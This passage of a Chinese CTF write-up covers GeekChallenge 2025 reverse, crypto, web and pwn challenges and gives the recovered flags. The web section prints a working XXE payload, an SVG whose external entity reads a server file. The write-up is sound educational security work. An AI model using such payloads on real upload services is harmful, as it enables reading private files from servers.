Samsara：没救了烧了吧**

**附件：final_yuanshen**

看了一下主函数逻辑，极其奇怪

![GeekChallenge 原稿截图 92](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image90.png)试着输入了一下![GeekChallenge 原稿截图 93](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image91.png)Gensh1n!，竟然成了。但是完全没有看到任何与flag有关的信息。

试着gdb看一下global_nodes，发现内容是geek2025

这是一种直觉吧，这应该是一个密钥.

于是试着看看这个反调试怎么个事儿，发现好像绕不过去

于是只好看看，真正的加密函数到底是个啥，于是看到了![GeekChallenge 原稿截图 94](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image92.png)validate_key

![GeekChallenge 原稿截图 95](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image93.png)汇编和反编译都看不出什么问题但是这个家伙被交叉引用了：

于是看看cleanup函数

看到great基本上稳了，这应该就是真正的flag逻辑。

![GeekChallenge 原稿截图 96](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image94.png)![GeekChallenge 原稿截图 97](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image95.png)

这是一个![GeekChallenge 原稿截图 98](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image96.png)RC4流密码。

密钥是谁？当然是之前找到的geek2025

![GeekChallenge 原稿截图 99](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image97.png)点击result看看数组

![GeekChallenge 原稿截图 100](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image98.png)得到**SYC{50_y0u_pl@y_Gensh1n_too}**

### Week 3

#### GeekBinder

**あなたはどうして私と直接告白するのですか!ゲームではそうじゃない!あなたは私とチャットし、そして私の好感度を高めるべきです。たまに私にプレゼントを送り、そしてその特別な祝日に私と特別なインタラクションがあります。最後に、ある私の内面の神秘的な出来事で、私に告白して、私はあなたと一緒にいることに同意し、そして私はあなたに私の特別なCGを見せますよ。あなたはどうして直接私と告白する!?ガラゲームではそんなことはない!私は受け入れない!!\
你为啥跟我直接表白啊？！😨嘎啦game里不是这样！😡你应该多跟我聊天☝，然后提升我的好感度。偶尔给我送送礼物，然后在那个特殊节日时候跟我有特殊互动☺️。最后在某个我内心神秘事件中，向我表白😮，我同意跟你在一起☺️，然后我给你看我的特殊CG啊😃。你怎么直接上来跟我表白！😡？嘎啦game里根本不是这样！😡我不接受！！😡😡😡**

**附件：GeekBinder.zip**

解压得到文件夹geek_release_linux

![GeekChallenge 原稿截图 101](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image99.png)有如下文件：

![GeekChallenge 原稿截图 102](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image100.png)据AI分析，关键的逻辑应该在/lib/libattr.so（事后复现，其它题目的话bin下面的client和server也是有可能有东西的）打开IDA Pro

![GeekChallenge 原稿截图 103](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image101.png)函数很少，一个个看呗，

明显aGeek2025就是一个密钥，点击看到是geek2025

![GeekChallenge 原稿截图 104](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image102.png)attr_xor_cipher显然是加密函数，调用了1119

密文呢？写在attr_get_hidden_cipher里面啦

![GeekChallenge 原稿截图 105](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image103.png)当然，AI是直接在密钥后面看到了密文，这也是很常见的密钥后面放密文的布局。

![GeekChallenge 原稿截图 106](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image104.png)最后混了dw和db，也不晓得怎么写这个脚本了，AI给了一个自动提取数据的。

好长啊**SYC{An@Iyz1ng_Th3_proc3ss3s_B3Tween_File3_1s_contr@ry_To_n0rm@l_pr@ctic3_1n_Re_eng1neer1ng}**

### Week 4

#### obfuscat3

**伟大的re神说过一切皆可瞪眼法，不过或许你也可以试试去混淆（歪头）\
（本来标的normal，然后sakura一直在旁边喊这能normal）（叹气）**

**附件：obfuscat3**

打开IDA，发现start函数伪代码标红可能有问题，于是找到了main：

![GeekChallenge 原稿截图 107](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image105.png)很快发现密文是![GeekChallenge 原稿截图 108](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image106.png)cipher，打开并且喂给ai提取出来就是了

密钥是53 61 6D 73 61 72 61

可见加密函数是obf_encode，打开看看

![GeekChallenge 原稿截图 109](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image107.png)![GeekChallenge 原稿截图 110](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image108.png)

![GeekChallenge 原稿截图 111](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image109.png)![GeekChallenge 原稿截图 112](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image110.png)AI识别出是RC4，但是最后一步改了一点

于是得到了这段让我泪崩的flag，真心感谢Samsara：

``` text
SYC{Alright_I_sti1l_h0pe_th3t_you_solved_the_chall3nge_by_deobfuscating_them_Geek_is_just_the_first_step_of_your_CTF_journey_Im_glad_I_could_be_part_of_your_growth_Good_luck_for_y0u!}
```

## Crypto

### Week 2

#### xor_revenge

**船新坂本,欢迎来玩.**

**附件：test.py**

第一关：

$$\mathbf{n = p \times q}$$

$$\mathbf{s = p \oplus q}$$

利用

$$\mathbf{q = p \oplus}\text{s}$$

$$\mathbf{n = p \times (p \oplus}\text{s}\mathbf{)}$$

然后逐位回溯：从最低位开始，逐位猜测$\mathbf{\ p\ }$的二进制位

第二关：

$$\mathbf{n = p \times q}$$

$${\mathbf{A = p}\mathbf{\&}\mathbf{q}
}{\mathbf{B = r}\mathbf{\&}\mathbf{p}
}$$

注意到

对于每一位 $i$（0 ≤ i \< 512）：

约束1：$\mathbf{p}\mathbf{\&}\mathbf{q = A}$

> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 1}$：$\mathbf{p}_{\mathbf{i}}\mathbf{= 1}$ 且 $\mathbf{q}_{\mathbf{i}}\mathbf{= 1}$
>
> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 0}$：$\mathbf{p}_{\mathbf{i}}$ 和 $\mathbf{q}_{\mathbf{i}}$ 至少有一个为 $0$

约束2：$\mathbf{r}\mathbf{\&}\mathbf{p = B}$

> 如果 $\mathbf{r}_{\mathbf{i}}\mathbf{= 1}$：$\mathbf{p}_{\mathbf{i}}\mathbf{=}\mathbf{B}_{\mathbf{i}}$
>
> 如果 $\mathbf{r}_{\mathbf{i}}\mathbf{= 0}$：$\mathbf{p}_{\mathbf{i}}$ 无直接约束（但仍受约束1限制）

对于每一位，有4种可能的 $\mathbf{(}\mathbf{p}_{\mathbf{i}}\mathbf{,}\mathbf{q}_{\mathbf{i}}\mathbf{)}$ 组合：$(0,0),\ (0,1),\ (1,0),\ (1,1)$

1.  **当 **$\mathbf{r}_{\mathbf{i}}\mathbf{= 1}$** 时**：

    - <span class="math-inline"><script type="math/tex">\mathbf{p}_{\mathbf{i}}</script></span> 被固定为 <span class="math-inline"><script type="math/tex">\mathbf{B}_{\mathbf{i}}</script></span>

    - 再结合 <span class="math-inline"><script type="math/tex">\mathbf{A}_{\mathbf{i}}</script></span>：

> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 1}$：必须 $\mathbf{B}_{\mathbf{i}}\mathbf{= 1}$（否则冲突）
>
> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 0}$：则 $\mathbf{q}_{\mathbf{i}}\mathbf{= 0}$（因为 $\mathbf{p}_{\mathbf{i}}\mathbf{=}\mathbf{B}_{\mathbf{i}}$ 已定）

2.  **当 **$\mathbf{r}_{\mathbf{i}}\mathbf{= 0}$** 时**：

    - <span class="math-inline"><script type="math/tex">\mathbf{p}_{\mathbf{i}}</script></span> 无直接约束，但受 <span class="math-inline"><script type="math/tex">\mathbf{A}_{\mathbf{i}}</script></span> 限制：

> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 1}$：$\mathbf{p}_{\mathbf{i}}\mathbf{= 1}$，$\mathbf{q}_{\mathbf{i}}\mathbf{= 1}$
>
> ![GeekChallenge 原稿截图 113](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image111.png)如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 0}$：$\mathbf{p}_{\mathbf{i}}$ 和 $\mathbf{q}_{\mathbf{i}}$ 至少一个为 0

![GeekChallenge 原稿截图 114](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image112.png)![GeekChallenge 原稿截图 115](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image113.png)

![GeekChallenge 原稿截图 116](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image114.png)![GeekChallenge 原稿截图 117](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image115.png)

``` text
SYC{hahaha_th1_factor_is_N0t_ha16}
```

### Week 3

#### eazy_RSA?

**Is RSA secure when we encrypt p and q separately without knowing n?**

**Hint:If you have learned lattice~**

**附件：ezrsa.zip**

![GeekChallenge 原稿截图 118](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image119.jpeg)![GeekChallenge 原稿截图 119](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image117.jpeg)![GeekChallenge 原稿截图 120](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image118.jpeg)累了，让AI嗦一下

``` text
SYC{y0u_sh0u1d_learn_a_l0t_a0bout_LLL}
```

![GeekChallenge 原稿截图 121](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image119.png)

#### ez_lwe

**Alice说bob的音响放的摇滚乐全身噪音,bob不服气,表示我的noise维持在同一水平,这是一种和谐和美妙**

![GeekChallenge 原稿截图 122](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image120.png)![GeekChallenge 原稿截图 123](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image121.png)**附件:lwe.py**

![GeekChallenge 原稿截图 124](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image122.png)![GeekChallenge 原稿截图 125](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image123.png)

``` text
SYC{fuck_It_to0_n0s1y_I_wanna_to_slee_121p1p_s1hit1}
```

![GeekChallenge 原稿截图 126](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image124.png)

**批评一下，flag怎么还骂人呢**

被搞了很久的是，sage自动转.sage.py的时候^变成\*\*了，卡了好久。这个bug得记住

#### Hensel

**想到魔法部来吗？先偷偷把“速速变大”咒学会哦！**

**附件：hensel.zip**

梳理一下加密过程

$$\mathbf{s₀\  = \ seed}$$

$$\mathbf{sᵢ\  = \ a\  \times \ sᵢ₋₁\ mod\ }\mathbf{2}^{\mathbf{256}}\mathbf{,\ i\  \geq \ 1}$$

$$\mathbf{pⱼ\  = \ (sₖ\ \|\ sₖ₊₁\ \|\ sₖ₊₂\ \|\ sₖ₊₃)₁₀}$$

$$\mathbf{\ \ \  = \ sₖ\  \times \ }\mathbf{2}^{\mathbf{768}}\mathbf{\  + \ sₖ₊₁\  \times}\mathbf{2}^{\mathbf{512}}\mathbf{\  + \ sₖ₊₂\  \times \ }\mathbf{2}^{\mathbf{256}}\mathbf{\  + \ sₖ₊₃}$$

验证条件：

1.  $bit\_ length(\mathbf{p}_{\mathbf{j}})\  = \ 1024$

2.  $\mathbf{p}_{\mathbf{j}}\  \in \ \mathbb{P}$

若不满足，废弃此数

设成功生成的四个素数为** **$\mathbf{p}_{\mathbf{0,}}\mathbf{p}_{\mathbf{1}}\mathbf{,}\mathbf{p}_{\mathbf{2}}\mathbf{,}\mathbf{p}_{\mathbf{3}}$

$$\mathbf{n\  = \ }\prod_{}^{}\mathbf{p}_{\mathbf{j}}\mathbf{,\ j = 0\ to\ 3}$$

$$\mathbf{\varphi(n)\  =}\prod_{}^{}{\mathbf{(}\mathbf{p}}_{\mathbf{j}}\mathbf{- 1),\ j =}0\ to\ 3$$

$$\mathbf{e\  = \ }65537$$

$$\mathbf{m\  = \ bytes\_ to\_ long(flag)}$$

$$\mathbf{c\  \equiv \ }\mathbf{m}^{\mathbf{e}}\mathbf{\ (mod\ n)}$$

输出$\mathbf{(n,e,c,a)}$

注意到线性同余生成器$\mathbf{LCG}$

有如下关系：

$$\mathbf{p}_{\mathbf{j}} \equiv \mathbf{s}_{\mathbf{k}_{\mathbf{j}}}\mathbf{(mod\ }2^{256}\mathbf{)}$$

其中$\mathbf{s}_{\mathbf{k}_{\mathbf{j}}}$是生成$\mathbf{p}_{\mathbf{j}}$的时候$\mathbf{LCG}$的初状态

$$\mathbf{n\  = \ }\prod_{}^{}\mathbf{p}_{\mathbf{j}}$$

则***\***

$$\mathbf{n} \equiv \mathbf{\ }\prod_{}^{}\mathbf{p}_{\mathbf{j}} \equiv \prod_{}^{}\mathbf{s}_{\mathbf{k}_{\mathbf{j}}}\mathbf{(mod\ }2^{256}\mathbf{)}$$

关键在于

设生成四个素数过程中总共经历了$\ \mathbf{K}$次失败尝试，则状态索引关系为：

$$\mathbf{k}_{\mathbf{0}}\mathbf{\  = \ }0$$

$$\mathbf{k}_{\mathbf{1}}\mathbf{\  = \ }4\mathbf{\  + \ }4\mathbf{f}_{\mathbf{1}}$$

$$\mathbf{k}_{\mathbf{2}}\mathbf{= \ }8\mathbf{\  + \ }4\mathbf{f}_{\mathbf{1}}\mathbf{+ \ }4\mathbf{f}_{\mathbf{2}}\mathbf{\ \ }$$

$$\mathbf{k}_{\mathbf{3}}\mathbf{\  = \ }12\mathbf{\  + \ }4\mathbf{f}_{\mathbf{1}}\mathbf{\  + \ }4\mathbf{f}_{\mathbf{2}}\mathbf{\ \  + \ }4\mathbf{f}_{\mathbf{3}}\mathbf{\ }$$

其中$\mathbf{f}_{\mathbf{i}}$是生成第$\mathbf{i}$个素数时的失败次数。

又根据同余的线性性，$\mathbf{s}_{\mathbf{k}}\mathbf{= \ }\mathbf{a}^{\mathbf{k}}\mathbf{\  \times \ seed\ mod\ }2²⁵⁶$

$$\mathbf{n\  \equiv \ }\mathbf{s}_{\mathbf{k}_{\mathbf{0}}}\mathbf{\times}\mathbf{s}_{\mathbf{k}_{\mathbf{1}}}\mathbf{\  \times}\mathbf{s}_{\mathbf{k}_{\mathbf{2}}}\mathbf{\  \times \ }\mathbf{s}_{\mathbf{k}_{\mathbf{3}}}\mathbf{\ (mod\ }2^{256}\mathbf{\ )}$$

$$\mathbf{\ \  \equiv \ }\mathbf{a}^{\mathbf{24}}\mathbf{\  \times}\mathbf{a}^{\mathbf{4(3}\mathbf{f}_{\mathbf{1}}\mathbf{+ 2}\mathbf{f}_{\mathbf{2}}\mathbf{+}\mathbf{f}_{\mathbf{3}}\mathbf{)}}\mathbf{\times \ }\mathbf{seed}^{\mathbf{4}}\mathbf{\ (mod\ }2^{256}\mathbf{)}$$

$$\mathbf{\equiv \ }\mathbf{a}^{\mathbf{24}}\mathbf{\  \times}\mathbf{a}^{\mathbf{4K}}\mathbf{\times \ }\mathbf{seed}^{\mathbf{4}}\mathbf{\ (mod\ }2^{256}\mathbf{)}$$

$$\mathbf{seed}^{\mathbf{4}}\mathbf{\equiv n \times}\mathbf{a}^{\mathbf{- (24 + 4K)}}\mathbf{(mod\ }2^{256}\mathbf{)}$$

可以通过两次开平方求解

利用$\mathbf{Hensel}$定理的牛顿迭代法求解$\mathbf{seed}$，

$$\mathbf{x}_{\mathbf{n + 1}}\mathbf{\  \equiv \ }\mathbf{x}_{\mathbf{n}}\mathbf{- \ f(}\mathbf{x}_{\mathbf{n}}\mathbf{)/f'(}\mathbf{x}_{\mathbf{n}}\mathbf{)\  \equiv \ (}\mathbf{x}_{\mathbf{n}}\mathbf{\  + \ a/}\mathbf{x}_{\mathbf{n}}\mathbf{)/}2\mathbf{\ (mod\ }pᵏ⁺¹\mathbf{)}$$

![GeekChallenge 原稿截图 127](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image125.png)再进行正向验证是否得到$\mathbf{n}$

![GeekChallenge 原稿截图 128](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image126.png)

![GeekChallenge 原稿截图 129](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image127.png)

![GeekChallenge 原稿截图 130](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image128.png)

``` text
SYC{ras3_t0_h1gh3r_power5}
```

#### EZ_LCG

**What would you do in real life if you wanted to read a file but it was encrypted?**

**附件：lcg_encrypted.7z**

附件加密不知<span class="mark">何意味</span>？不过后来给了密码crypto

![GeekChallenge 原稿截图 131](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image129.png)![GeekChallenge 原稿截图 132](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image130.png)![GeekChallenge 原稿截图 133](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image131.png)

![GeekChallenge 原稿截图 134](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image132.png)![GeekChallenge 原稿截图 135](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image133.png)

``` text
SYC{when_meet_LLL_W1th_Lc0}
```

![GeekChallenge 原稿截图 136](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image134.png)

### Week 4

#### SBOX-revenge

**能帮我恢复一下吗**

**附件：task.py**

**选择明文攻击 (CPA)**。由于 P 置换是线性的（针对位操作），且已知 P 和 S 盒，我们可以对公式进行逆变换：

$$C = P\left( S\left( M \oplus K_{1} \right) \right) \oplus K_{2}$$

对两边应用逆置换$P^{- 1}$（注意 P 是位置换，对异或运算满足分配律）：

$$P^{- 1}(C) = S\left( M \oplus K_{1} \right) \oplus P^{- 1}\left( K_{2} \right)$$

令$C' = P^{- 1}(C)$，$K_{2}' = P^{- 1}(K_{2})$，公式变为：

$$C' = S\left( M \oplus K_{1} \right) \oplus K_{2}$$

由于 S 盒是逐字节操作的，上述公式可以拆解为 16 个独立的字节方程。对于第$i$个字节：

$$C_{i}' = S(M_{i} \oplus K_{1,i}) \oplus K_{2,i}'$$

![GeekChallenge 原稿截图 137](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image135.png)![GeekChallenge 原稿截图 138](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image136.png)

![GeekChallenge 原稿截图 139](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image137.png)![GeekChallenge 原稿截图 140](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image138.png)

![GeekChallenge 原稿截图 141](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image139.png)![GeekChallenge 原稿截图 142](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image140.png)

``` text
SYC{this_is_new_gys_flag_oioioio}
```

#### 虎皮青椒

**醋加太多啦！你可以让它重新变好吃吗？🔥🍋🌶️🍽️**

**附件：server.py**

![GeekChallenge 原稿截图 143](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image141.png)

![GeekChallenge 原稿截图 144](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image142.png)![GeekChallenge 原稿截图 145](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image143.png)![GeekChallenge 原稿截图 146](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image144.png)

![GeekChallenge 原稿截图 147](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image145.png)![GeekChallenge 原稿截图 148](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image146.png)

![GeekChallenge 原稿截图 149](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image147.png)![GeekChallenge 原稿截图 150](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image148.png)

![GeekChallenge 原稿截图 151](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image149.png)![GeekChallenge 原稿截图 152](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image150.png)

![GeekChallenge 原稿截图 153](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image151.png)

``` text
SYC{H31l_Chef_MVP_u_recOvereD_7he_tRue_OIL_sp@ce!}
```

此题巨难，后期再研究研究……\[debug\]模式下数据量也巨大无比，终端都塞爆了

## Web

### Week 3

#### Image Viewer

**安全的在线图片预览网站**

![GeekChallenge 原稿截图 154](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image152.png)文件上传问题，SVG被允许，重要漏洞

构建probe.svg:

``` xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag" > ]>
<svg width="800" height="600" xmlns="http://www.w3.org/2000/svg">
<text x="50" y="300" font-size="40" fill="red">&xxe;</text>
</svg>
```

``` text
SYC{Go0d_SVG_worK}
```

### Week 4

#### AISCREAM

**坚不可摧的审计函数？然而并没有什么用。附件：\_\_.zip**

![GeekChallenge 原稿截图 155](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image153.png)

![GeekChallenge 原稿截图 156](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image154.png)![GeekChallenge 原稿截图 157](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image155.png)![GeekChallenge 原稿截图 158](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image156.png)

![GeekChallenge 原稿截图 159](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image157.png)![GeekChallenge 原稿截图 160](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image158.png)

做题时得到的flag是**SYC{EvilScre@m_019aafb29aa674fda42e1a85fd61c88f}**![GeekChallenge 原稿截图 161](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image159.png)

## Pwn

### Week 1

#### Mission Calculator

**初次见面，特工。恭喜你在前些日子通过了考核，正式成为0Geek小组的一员。\
这将是你Geek生涯的起点，作为新晋成员，你的导师Dr.K发布了一个算数任务，想要考察一下菜鸟们的数学能力。\
我想这难不倒你，快去签个到吧。别作弊哦！**

**附件：calc**

这题想多了……一开始在尝试一些基础漏洞，比如整数溢出，格式化字符串漏洞……

![GeekChallenge 原稿截图 162](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image160.png)后来没看见啥问题，就脚本解决了……（你不会真想在20秒内口算50题吧？）

``` text
SYC{m4th-15s0-435y-019a3524172a74fb964c677d03a48c43}
```

## 总结

**写个小结吧，这一个月过的很快很快，也很累很累……当然最开心的还是有所收获并且被队长带飞😃😃😃非常高兴认识各位出题人们，和群内各位大佬交流也很有意思……前路漫漫不知几何，有机会的话明年再见！**

**Ade,my GeekChallenge_2025!**

**--Rekjo completed in 2025 November 27<sup>th</sup> 19:25 From Cha_god_molmol**
